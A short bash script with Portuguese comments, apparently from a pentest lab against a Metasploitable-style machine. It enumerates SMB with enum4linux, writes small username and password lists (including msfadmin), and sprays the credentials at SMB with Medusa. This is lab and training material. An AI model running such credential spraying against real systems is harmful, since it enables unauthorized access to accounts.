#!/bin/bash

# Enumerar informações SMB
enum4linux -a IP_MAQUINA | tee enum4_output.txt

# Consultar o resultado da enumeração
less enum4_output.txt

# Criar lista de usuários para o laboratório
echo -e "user\nmsfadmin\nservice\npiriquito" > users_spray.txt

# Criar lista de senhas para o laboratório
echo -e "password\n123456\nWelcome123\nmsfadmin\npriquitu" > senhas_spray.txt

# Teste SMB com Medusa
medusa -h IP_MAQUINA -U users_spray.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
